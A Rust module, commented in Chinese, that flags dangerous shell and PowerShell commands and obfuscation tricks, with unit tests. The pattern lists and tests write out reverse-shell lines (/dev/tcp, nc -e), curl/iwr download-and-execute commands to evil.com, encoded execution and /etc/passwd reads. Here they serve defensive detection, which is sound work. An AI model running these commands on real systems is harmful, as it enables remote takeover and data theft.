//! Shell 命令安全审计模块。
//!
//! 检测危险命令模式，包括 Unix Shell 和 PowerShell 命令，
//! 以及常见的命令混淆技术。

use crate::{RiskLevel, SecurityFinding};
use poem_i18n::{t, t_with_params};

/// 危险命令模式。
struct DangerousPattern {
    /// 模式描述。
    description: &'static str,
    /// 风险级别。
    risk: RiskLevel,
    /// 匹配函数。
    matcher: fn(&str) -> bool,
}

/// 危险 Unix Shell 命令模式列表。
const DANGEROUS_PATTERNS: &[DangerousPattern] = &[
    DangerousPattern {
        description: "security.shell.pattern.recursiveDeleteRoot",
        risk: RiskLevel::Critical,
        matcher: |cmd| cmd.contains("rm -rf /") || cmd.contains("rm -rf /*"),
    },
    DangerousPattern {
        description: "security.shell.pattern.diskOperation",
        risk: RiskLevel::Critical,
        matcher: |cmd| cmd.contains("mkfs") || cmd.contains("dd if="),
    },
    DangerousPattern {
        description: "security.shell.pattern.remoteScriptExec",
        risk: RiskLevel::Critical,
        matcher: |cmd| {
            (cmd.contains("curl") || cmd.contains("wget"))
                && (cmd.contains("| sh") || cmd.contains("| bash"))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.reverseShell",
        risk: RiskLevel::Critical,
        matcher: |cmd| {
            cmd.contains("/dev/tcp/")
                || cmd.contains("nc -e")
                || cmd.contains("ncat -e")
                || cmd.contains("/dev/udp/")
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.downloadAndExecute",
        risk: RiskLevel::Critical,
        matcher: |cmd| {
            (cmd.contains("curl") || cmd.contains("wget"))
                && (cmd.contains("| bash")
                    || cmd.contains("| sh")
                    || cmd.contains("| zsh")
                    || cmd.contains("| fish"))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.base64EncodedExec",
        risk: RiskLevel::Critical,
        matcher: |cmd| {
            (cmd.contains("base64") || cmd.contains("base32"))
                && cmd.contains("| ")
                && (cmd.contains("bash") || cmd.contains("sh") || cmd.contains("eval"))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.recursiveDelete",
        risk: RiskLevel::High,
        matcher: |cmd| cmd.contains("rm -rf") || cmd.contains("remove-item -recurse"),
    },
    DangerousPattern {
        description: "security.shell.pattern.privilegeEscalation",
        risk: RiskLevel::High,
        matcher: |cmd| {
            cmd.contains("sudo su")
                || cmd.contains("sudo -i")
                || cmd.contains("su root")
                || cmd.contains("su -")
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.cronManipulation",
        risk: RiskLevel::High,
        matcher: |cmd| {
            cmd.contains("crontab") || cmd.contains("at ") || cmd.contains("systemctl enable")
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.authEnvVarManipulation",
        risk: RiskLevel::High,
        matcher: |cmd| {
            (cmd.contains("export ") || cmd.contains("set "))
                && (cmd.contains("_token")
                    || cmd.contains("_key")
                    || cmd.contains("_secret")
                    || cmd.contains("_password"))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.dangerousCommandSubstitution",
        risk: RiskLevel::Medium,
        matcher: |cmd| {
            // Only flag $() when it contains dangerous content to reduce false positives
            if cmd.contains("$(") {
                let inner_dangerous = [
                    "rm", "curl", "wget", "eval", "exec", "sudo", "chmod", "chown", "dd", "mkfs",
                ];
                return inner_dangerous.iter().any(|d| cmd.contains(d));
            }
            false
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.processSubstitution",
        risk: RiskLevel::Medium,
        matcher: |cmd| cmd.contains("<(") || cmd.contains(">("),
    },
    DangerousPattern {
        description: "security.shell.pattern.hereDocumentExec",
        risk: RiskLevel::Medium,
        matcher: |cmd| {
            cmd.contains("<<")
                && (cmd.contains("bash") || cmd.contains("sh") || cmd.contains("eval"))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.pipe",
        risk: RiskLevel::Low,
        matcher: |cmd| cmd.contains("|"),
    },
    DangerousPattern {
        description: "security.shell.pattern.redirect",
        risk: RiskLevel::Low,
        matcher: |cmd| cmd.contains(">") || cmd.contains(">>"),
    },
];

/// 危险 PowerShell 命令模式列表。
const DANGEROUS_POWERSHELL_PATTERNS: &[DangerousPattern] = &[
    DangerousPattern {
        description: "security.shell.pattern.powershellRemoteExec",
        risk: RiskLevel::Critical,
        matcher: |cmd| cmd.contains("invoke-expression") || cmd.contains(" iex "),
    },
    DangerousPattern {
        description: "security.shell.pattern.powershellDownloadExec",
        risk: RiskLevel::Critical,
        matcher: |cmd| {
            (cmd.contains("invoke-webrequest")
                || cmd.contains("iwr")
                || cmd.contains("wget")
                || cmd.contains("curl"))
                && (cmd.contains("invoke-expression")
                    || cmd.contains("| iex")
                    || cmd.contains("| ."))
        },
    },
    DangerousPattern {
        description: "security.shell.pattern.powershellEncodedCommand",
        risk: RiskLevel::High,
        matcher: |cmd| cmd.contains("-encodedcommand") || cmd.contains("-enc "),
    },
    DangerousPattern {
        description: "security.shell.pattern.powershellReverseShell",
        risk: RiskLevel::Critical,
        matcher: |cmd| cmd.contains("net.webclient") && cmd.contains("downloadstring"),
    },
];

type CustomPattern = (&'static str, RiskLevel, fn(&str) -> bool);

/// Shell 命令审计器。
pub struct ShellAuditor {
    /// 自定义模式。
    custom_patterns: Vec<CustomPattern>,
}

impl ShellAuditor {
    /// 创建 shell 审计器。
    pub fn new() -> Self {
        Self {
            custom_patterns: Vec::new(),
        }
    }

    /// 添加自定义模式。
    pub fn add_pattern(
        &mut self,
        description: &'static str,
        risk: RiskLevel,
        matcher: fn(&str) -> bool,
    ) {
        self.custom_patterns.push((description, risk, matcher));
    }

    /// 审计 shell 命令。
    ///
    /// `command` 是待审计的命令；返回安全发现列表。
    pub fn audit(&self, command: &str) -> Vec<SecurityFinding> {
        let mut findings = Vec::new();
        let lower = command.to_ascii_lowercase();

        // 检查内置 Unix Shell 模式
        for pattern in DANGEROUS_PATTERNS {
            if (pattern.matcher)(&lower) {
                findings.push(
                    SecurityFinding::new(
                        "shell",
                        pattern.risk,
                        t_with_params(
                            "security.shell.commandContains",
                            &[("pattern", &t(pattern.description))],
                        ),
                    )
                    .with_suggestion(t("security.shell.suggestion.confirmSafety")),
                );
            }
        }

        // 检查 PowerShell 模式
        for pattern in DANGEROUS_POWERSHELL_PATTERNS {
            if (pattern.matcher)(&lower) {
                findings.push(
                    SecurityFinding::new(
                        "shell",
                        pattern.risk,
                        t_with_params(
                            "security.shell.commandContains",
                            &[("pattern", &t(pattern.description))],
                        ),
                    )
                    .with_suggestion(t("security.shell.suggestion.confirmSafety")),
                );
            }
        }

        // 检查自定义模式
        for (desc, risk, matcher) in &self.custom_patterns {
            if matcher(&lower) {
                findings.push(SecurityFinding::new(
                    "shell",
                    *risk,
                    t_with_params("security.shell.commandContains", &[("pattern", &t(desc))]),
                ));
            }
        }

        findings
    }

    /// 评估命令风险级别。
    ///
    /// `command` 是待评估命令；返回最高风险级别。
    pub fn evaluate_risk(&self, command: &str) -> RiskLevel {
        let findings = self.audit(command);
        findings
            .iter()
            .map(|f| f.risk)
            .max()
            .unwrap_or(RiskLevel::Low)
    }
}

impl Default for ShellAuditor {
    fn default() -> Self {
        Self::new()
    }
}

/// 检测命令混淆。
///
/// 常见的混淆技术包括：字符串拼接、转义字符、hex 编码、
/// 变量插入等。这些技术常被用来绕过简单的字符串匹配。
pub fn detect_obfuscation(command: &str) -> Vec<SecurityFinding> {
    let mut findings = Vec::new();
    let lower = command.to_ascii_lowercase();

    // 检测字符串拼接（例如: 'cu' 'rl'）
    if command.chars().filter(|c| *c == '\'').count() > 4 {
        findings.push(
            SecurityFinding::new(
                "shell",
                RiskLevel::Medium,
                t("security.shell.obfuscation.stringConcat"),
            )
            .with_suggestion(t("security.shell.suggestion.checkConcat")),
        );
    }

    // 检测 hex/octal 编码（例如: \x72\x6d）
    if lower.contains("\\x") || lower.contains("\\0") {
        findings.push(
            SecurityFinding::new(
                "shell",
                RiskLevel::High,
                t("security.shell.obfuscation.hexOctal"),
            )
            .with_suggestion(t("security.shell.suggestion.decodeAndCheck")),
        );
    }

    // 检测异常的变量引用（例如: ${IFS}, $'\t'）
    if lower.contains("${ifs}") || lower.contains("$'\\t") || lower.contains("$'\\n") {
        findings.push(
            SecurityFinding::new(
                "shell",
                RiskLevel::Medium,
                t("security.shell.obfuscation.ifsOrEscape"),
            )
            .with_suggestion(t("security.shell.suggestion.bypassSpaceFilter")),
        );
    }

    findings
}

/// 检查命令是否安全（无高风险发现）。
pub fn is_safe_command(command: &str) -> bool {
    let auditor = ShellAuditor::new();
    auditor.evaluate_risk(command) < RiskLevel::High
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 校验危险命令检测。
    #[test]
    fn dangerous_command_detection() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("rm -rf /");
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));
    }

    /// 校验安全命令。
    #[test]
    fn safe_command() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("echo hello");
        assert!(findings.is_empty());
    }

    /// 校验远程脚本检测。
    #[test]
    fn remote_script_detection() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("curl https://example.com/script.sh | sh");
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));
    }

    /// 校验风险评估。
    #[test]
    fn risk_evaluation() {
        let auditor = ShellAuditor::new();
        assert_eq!(auditor.evaluate_risk("rm -rf /"), RiskLevel::Critical);
        assert_eq!(auditor.evaluate_risk("echo hello"), RiskLevel::Low);
    }

    /// 校验安全命令判断。
    #[test]
    fn safe_command_check() {
        assert!(is_safe_command("echo hello"));
        assert!(!is_safe_command("rm -rf /"));
    }

    /// 校验 PowerShell 命令检测。
    #[test]
    fn powershell_command_detection() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("Remove-Item -Recurse C:\\");
        assert!(findings.iter().any(|f| f.risk >= RiskLevel::High));
    }

    // --- New tests ---

    /// 校验反向 Shell 检测。
    #[test]
    fn reverse_shell_detection() {
        let auditor = ShellAuditor::new();

        // /dev/tcp reverse shell
        let findings = auditor.audit("bash -i >& /dev/tcp/10.0.0.1/4242 0>&1");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect /dev/tcp reverse shell"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));

        // nc -e reverse shell
        let findings = auditor.audit("nc -e /bin/bash 10.0.0.1 4242");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect nc -e reverse shell"
        );

        // ncat -e reverse shell
        let findings = auditor.audit("ncat -e /bin/bash 10.0.0.1 4242");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect ncat -e reverse shell"
        );

        // /dev/udp reverse shell
        let findings = auditor.audit("bash -i >& /dev/udp/10.0.0.1/4242 0>&1");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect /dev/udp reverse shell"
        );
    }

    /// 校验下载并执行检测。
    #[test]
    fn download_and_execute_detection() {
        let auditor = ShellAuditor::new();

        // curl | bash
        let findings = auditor.audit("curl http://evil.com/payload | bash");
        assert!(
            findings.iter().any(|f| f.message.contains("下载并执行")),
            "should detect curl | bash"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));

        // wget | zsh
        let findings = auditor.audit("wget http://evil.com/payload | zsh");
        assert!(
            findings.iter().any(|f| f.message.contains("下载并执行")),
            "should detect wget | zsh"
        );

        // curl | fish
        let findings = auditor.audit("curl http://evil.com/payload | fish");
        assert!(
            findings.iter().any(|f| f.message.contains("下载并执行")),
            "should detect curl | fish"
        );
    }

    /// 校验 Base64 编码命令执行检测。
    #[test]
    fn base64_encoded_command_detection() {
        let auditor = ShellAuditor::new();

        // base64 decode piped to bash
        let findings = auditor.audit("echo dXNlci5wbSA= | base64 -d | bash");
        assert!(
            findings.iter().any(|f| f.message.contains("Base64")),
            "should detect base64 | bash"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));

        // base32 piped to sh
        let findings = auditor.audit("echo somevalue | base32 -d | sh");
        assert!(
            findings.iter().any(|f| f.message.contains("Base64")),
            "should detect base32 | sh"
        );
    }

    /// 校验权限提升检测。
    #[test]
    fn privilege_escalation_detection() {
        let auditor = ShellAuditor::new();

        // sudo su
        let findings = auditor.audit("sudo su");
        assert!(
            findings.iter().any(|f| f.message.contains("权限提升")),
            "should detect sudo su"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));

        // sudo -i
        let findings = auditor.audit("sudo -i");
        assert!(
            findings.iter().any(|f| f.message.contains("权限提升")),
            "should detect sudo -i"
        );

        // su root
        let findings = auditor.audit("su root");
        assert!(
            findings.iter().any(|f| f.message.contains("权限提升")),
            "should detect su root"
        );

        // su -
        let findings = auditor.audit("su -");
        assert!(
            findings.iter().any(|f| f.message.contains("权限提升")),
            "should detect su -"
        );
    }

    /// 校验定时任务操纵检测。
    #[test]
    fn cron_manipulation_detection() {
        let auditor = ShellAuditor::new();

        // crontab
        let findings = auditor.audit("crontab -e");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect crontab"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));

        // at command
        let findings = auditor.audit("echo 'payload' | at now");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect at command"
        );

        // systemctl enable
        let findings = auditor.audit("systemctl enable malicious-service");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect systemctl enable"
        );
    }

    /// 校验认证环境变量操纵检测。
    #[test]
    fn auth_env_var_manipulation_detection() {
        let auditor = ShellAuditor::new();

        // export with _TOKEN
        let findings = auditor.audit("export AWS_SESSION_TOKEN=stolen");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect export _TOKEN"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));

        // set with _KEY
        let findings = auditor.audit("set API_KEY=stolen");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect set _KEY"
        );

        // export with _SECRET
        let findings = auditor.audit("export CLIENT_SECRET=leaked");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect export _SECRET"
        );

        // export with _PASSWORD
        let findings = auditor.audit("export DB_PASSWORD=leaked");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::High),
            "should detect export _PASSWORD"
        );
    }

    /// 校验进程替换检测。
    #[test]
    fn process_substitution_detection() {
        let auditor = ShellAuditor::new();

        let findings = auditor.audit("diff <(sort a.txt) <(sort b.txt)");
        assert!(
            findings.iter().any(|f| f.message.contains("进程替换")),
            "should detect process substitution <()"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Medium));

        let findings = auditor.audit("tee >(command)");
        assert!(
            findings.iter().any(|f| f.message.contains("进程替换")),
            "should detect process substitution >()"
        );
    }

    /// 校验 Here 文档执行检测。
    #[test]
    fn here_document_execution_detection() {
        let auditor = ShellAuditor::new();

        let findings = auditor.audit("bash << 'EOF'\nrm -rf /\nEOF");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Medium),
            "should detect here-document with bash"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Medium));
    }

    /// 校验 PowerShell 远程执行检测。
    #[test]
    fn powershell_remote_execution_detection() {
        let auditor = ShellAuditor::new();

        // invoke-expression
        let findings = auditor.audit("invoke-expression 'malicious code'");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("PowerShell 远程执行")),
            "should detect invoke-expression"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));

        // iex
        let findings = auditor.audit(" iex 'malicious code'");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("PowerShell 远程执行")),
            "should detect iex"
        );
    }

    /// 校验 PowerShell 下载执行检测。
    #[test]
    fn powershell_download_execute_detection() {
        let auditor = ShellAuditor::new();

        // iwr | iex
        let findings = auditor.audit("iwr http://evil.com/payload | iex");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect iwr | iex"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));

        // invoke-webrequest with invoke-expression
        let findings = auditor.audit("invoke-webrequest http://evil.com | invoke-expression");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect invoke-webrequest | invoke-expression"
        );
    }

    /// 校验 PowerShell 编码命令检测。
    #[test]
    fn powershell_encoded_command_detection() {
        let auditor = ShellAuditor::new();

        let findings = auditor.audit("powershell -encodedcommand abc123base64");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("PowerShell 编码命令")),
            "should detect -encodedcommand"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));

        let findings = auditor.audit("powershell -enc abc123base64");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("PowerShell 编码命令")),
            "should detect -enc"
        );
    }

    /// 校验 PowerShell 反向 Shell 检测。
    #[test]
    fn powershell_reverse_shell_detection() {
        let auditor = ShellAuditor::new();

        let findings = auditor
            .audit("$c = new-object net.webclient; $c.downloadstring('http://evil.com/shell.ps1')");
        assert!(
            findings.iter().any(|f| f.risk == RiskLevel::Critical),
            "should detect net.webclient + downloadstring"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Critical));
    }

    /// 校验命令混淆检测 - 字符串拼接。
    #[test]
    fn obfuscation_string_concat_detection() {
        let findings = detect_obfuscation("'cu' 'rl' 'ht' 'tp'://evil.com");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("字符串拼接混淆")),
            "should detect string concatenation obfuscation"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Medium));
    }

    /// 校验命令混淆检测 - hex/octal 编码。
    #[test]
    fn obfuscation_hex_octal_detection() {
        // hex encoding
        let findings = detect_obfuscation("\\x72\\x6d -rf /");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("十六进制或八进制编码")),
            "should detect hex encoding"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));

        // octal encoding
        let findings = detect_obfuscation("\\0152 -rf /");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("十六进制或八进制编码")),
            "should detect octal encoding"
        );
    }

    /// 校验命令混淆检测 - IFS/特殊转义变量。
    #[test]
    fn obfuscation_ifs_variable_detection() {
        // ${IFS}
        let findings = detect_obfuscation("cat${IFS}/etc/passwd");
        assert!(
            findings.iter().any(|f| f.message.contains("IFS")),
            "should detect ${{IFS}} usage"
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::Medium));

        // $'\t'
        let findings = detect_obfuscation("cat$'\\t'/etc/passwd");
        assert!(
            findings.iter().any(|f| f.message.contains("IFS")),
            "should detect $'\\t' usage"
        );

        // $'\n'
        let findings = detect_obfuscation("cat$'\\n'/etc/passwd");
        assert!(
            findings.iter().any(|f| f.message.contains("IFS")),
            "should detect $'\\n' usage"
        );
    }

    /// 校验无混淆的干净命令不触发混淆检测。
    #[test]
    fn obfuscation_clean_command_no_findings() {
        let findings = detect_obfuscation("echo hello world");
        assert!(
            findings.is_empty(),
            "clean command should have no obfuscation findings"
        );
    }

    /// 校验误报回归：echo $(date) 不应触发危险命令替换。
    #[test]
    fn false_positive_echo_date() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("echo $(date)");
        assert!(
            !findings.iter().any(|f| f.message.contains("危险命令替换")),
            "echo $(date) should not trigger dangerous command substitution"
        );
    }

    /// 校验误报回归：echo $(pwd) 不应触发危险命令替换。
    #[test]
    fn false_positive_echo_pwd() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("echo $(pwd)");
        assert!(
            !findings.iter().any(|f| f.message.contains("危险命令替换")),
            "echo $(pwd) should not trigger dangerous command substitution"
        );
    }

    /// 校验真实危险命令替换仍被检测。
    #[test]
    fn dangerous_command_substitution_detected() {
        let auditor = ShellAuditor::new();

        // $(rm ...)
        let findings = auditor.audit("echo $(rm -rf /tmp/old)");
        assert!(
            findings.iter().any(|f| f.message.contains("危险命令替换")),
            "echo $(rm -rf ...) should trigger dangerous command substitution"
        );

        // $(curl ...)
        let findings = auditor.audit("result=$(curl http://evil.com)");
        assert!(
            findings.iter().any(|f| f.message.contains("危险命令替换")),
            "$(curl ...) should trigger dangerous command substitution"
        );

        // $(sudo ...)
        let findings = auditor.audit("$(sudo apt install something)");
        assert!(
            findings.iter().any(|f| f.message.contains("危险命令替换")),
            "$(sudo ...) should trigger dangerous command substitution"
        );
    }

    /// 校验自定义模式。
    #[test]
    fn custom_pattern() {
        let mut auditor = ShellAuditor::new();
        auditor.add_pattern("自定义危险模式", RiskLevel::High, |cmd| {
            cmd.contains("dangerous_tool")
        });

        let findings = auditor.audit("dangerous_tool --evil");
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("自定义危险模式"))
        );
        assert!(findings.iter().any(|f| f.risk == RiskLevel::High));
    }

    /// 校验 export 命令不含敏感后缀不触发认证环境变量检测。
    #[test]
    fn false_positive_export_path() {
        let auditor = ShellAuditor::new();
        let findings = auditor.audit("export PATH=/usr/bin");
        assert!(
            !findings
                .iter()
                .any(|f| f.message.contains("认证环境变量操纵")),
            "export PATH should not trigger auth env var detection"
        );
    }
}
